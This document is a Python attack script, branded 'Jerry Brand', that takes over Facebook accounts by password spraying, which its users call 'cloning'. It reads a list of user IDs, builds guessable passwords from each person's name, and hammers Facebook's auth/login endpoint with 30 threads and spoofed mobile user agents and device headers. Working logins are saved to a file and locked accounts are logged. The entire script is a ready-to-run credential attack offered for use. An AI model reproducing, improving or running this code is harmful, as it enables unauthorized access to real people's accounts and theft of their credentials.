# Jerry Brand New Script 2025 - Optimized for All Devices & Old IDs
from os import path
import requests, random, uuid, string, hashlib, json
import os, base64, zlib, pip, urllib, urllib3
import platform, math, smtplib
import time, re, sys, subprocess
from concurrent.futures import ThreadPoolExecutor as tred

# --- Global Variables ---
loop = 0
oks = []
cps = []

# --- Multi-Device User Agent Generator (2025 Updated) ---
def SIM1():
    # Diversified Device Pool
    android_models = [
        ("SM-S928B", "samsung", "14"),       # S24 Ultra
        ("2409CPN10G", "Redmi", "14"),      # Redmi 14C
        ("iPhone16,1", "Apple", "18.1"),    # iPhone 16
        ("Pixel 9 Pro", "Google", "15"),    # Pixel 9
        ("CPH2607", "OPPO", "14"),          # Oppo Reno 12
        ("V2303", "vivo", "14"),            # Vivo V30
        ("OnePlus 12", "OnePlus", "14"),    # OnePlus 12
    ]
    
    model, brand, ver = random.choice(android_models)
    chrome_ver = f"{random.randint(120,130)}.0.{random.randint(6000,7000)}.{random.randint(100,200)}"
    fbav = f"{random.randint(440,460)}.0.0.{random.randint(10,99)}"
    fbbv = str(random.randint(550000000, 650000000))
    
    # Random Network Provider
    net = random.choice(['Jazz', 'Zong', 'Telenor', 'Ufone', 'Airtel', 'Jio', 'Verizon'])
    
    ua = (
        f"Mozilla/5.0 (Linux; Android {ver}; {model} Build/UP1A.{random.randint(230000,240000)}.001; wv) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
        f"Chrome/{chrome_ver} Mobile Safari/537.36 "
        f"[FBAN/FB4A;FBAV/{fbav};FBBV/{fbbv};FBDV/{model};"
        f"FBMF/{brand};FBBD/{brand};FBSV/{ver};FBOP/1;FBCR/{net}]"
    )
    return ua

# --- Branding Logo ---
logo=("""\033[1;32m
      ██╗███████╗██████╗ ██████╗ ██╗   ██╗
      ██║██╔════╝██╔══██╗██╔══██╗╚██╗ ██╔╝
      ██║█████╗  ██████╔╝██████╔╝ ╚████╔╝ 
 ██   ██║██╔══╝  ██╔══██╗██╔══██╗  ╚██╔╝  
 ╚█████╔╝███████╗██║  ██║██║  ██║   ██║   
  ╚════╝ ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   
-------------------------------------------
 𝗔𝗨𝗧𝗛𝗢𝗥   : Jerry Brand 🔥
 𝗙𝗘𝗔𝗧𝗨𝗥𝗘   : Old ID Cloning (2009-2014)
 𝗦𝗧𝗔𝗧𝗨𝗦    : All Device UA Added (2025)
 𝗩𝗘𝗥𝗦𝗜𝗢𝗡  : 5.0 (Vip)
--------------------------------------------""")

def linex():
    print('\033[1;32m--------------------------------------------')

def clear():
    os.system('clear')
    print(logo)

# --- Main Menu ---
def menu():
    try:
        clear()
        print(' [1] File Cloning (New + Old Mix) \n [2] Old ID Special (2009-2014) \n [0] Exit ')
        linex()
        xd = input('\033[1;33m[?] Choice : ')
        if xd in ['1','2']:
            file_cloning()
        elif xd == '0':
            exit()
        else:
            menu()
    except Exception as e:
        print(e)

# --- File Cloning Logic ---
def file_cloning():
    clear()
    file = input('\033[1;33m[-] Enter File Path : ')
    try:
        fo = open(file,'r').read().splitlines()
    except FileNotFoundError:
        print(' File not found! ')
        time.sleep(2)
        menu()
    
    clear()
    print(' [1] Method 2025 (Graph API) \n [2] Method Old (Mbasic/Touch)')
    linex()
    mthd = input('\033[1;32m[?] Choose : ')
    
    # Common password list for New & Old IDs
    # 2009-2014 IDs mostly use simple patterns
    plist = ['first last', 'first123', 'first1234', 'first12345', 'first786', 'last123', '786786', '000777', '112233', 'first@123']
    
    with tred(max_workers=30) as crack_submit:
        clear()
        print(f' Total IDs : {len(fo)}')
        print("\033[1;33m Cloning Started... [Use Airplane Mode 5s]")
        linex()                                        
        for user in fo:
            try:
                if '|' in user:
                    ids, names = user.split('|')
                else:
                    ids = user
                    names = "Jerry Brand" # Default name if not present
                crack_submit.submit(api_crack, ids, names, plist)
            except:pass

# --- Fast API Crack Method ---
def api_crack(ids, names, plist):
    global loop, oks, cps
    sys.stdout.write(f'\r \033[1;37m[JERRY] {loop}|\033[1;32mOK:{len(oks)} \r')
    sys.stdout.flush()
    
    fn = names.split(' ')[0].lower()
    try:
        ln = names.split(' ')[1].lower()
    except:
        ln = fn
        
    for pw in plist:
        pas = pw.replace('first', fn).replace('last', ln).replace('firstlast', fn+ln)
        ua = SIM1()
        
        # Optimized Headers for Old & New IDs
        head = {
            "User-Agent": ua,
            "Content-Type": "application/x-www-form-urlencoded",
            "Host": "graph.facebook.com",
            "X-FB-Net-HNI": str(random.randint(20000, 40000)),
            "X-FB-SIM-HNI": str(random.randint(20000, 40000)),
            "X-FB-Connection-Type": "MOBILE.LTE",
            "X-TBR": str(random.randint(1, 9)),
            "X-FB-HTTP-Engine": "Liger",
            "X-FB-Client-IP": "True",
            "X-FB-Server-Cluster": "True",
            "Accept-Encoding": "gzip, deflate",
        }
        
        data = {
            "adid": str(uuid.uuid4()),
            "format": "json",
            "device_id": str(uuid.uuid4()),
            "email": ids,
            "password": pas,
            "generate_analytics_claims": "1",
            "credentials_type": "password",
            "source": "login",
            "method": "auth.login",
            "enroll_misauth": "false",
            "generate_session_cookies": "1",
            "generate_machine_id": "1",
            "fb_api_req_friendly_name": "authenticate",
        }
        
        try:
            url = "https://b-graph.facebook.com/auth/login"
            res = requests.post(url, data=data, headers=head).json()
            
            if "session_key" in res:
                print(f'\r\r\033[1;32m [JERRY-OK] {ids} | {pas} \033[1;37m')
                with open('/sdcard/Jerry-OK.txt', 'a') as f:
                    f.write(ids+'|'+pas+'\n')
                oks.append(ids)
                break
            elif "error" in res and res["error"]["code"] == 405:
                # Checkpoint (CP) Logic
                print(f'\r\r\033[1;33m [JERRY-CP] {ids} | {pas} \033[1;37m')
                cps.append(ids)
                break
        except:
            time.sleep(5)
    
    loop += 1

if __name__ == '__main__':
    menu()
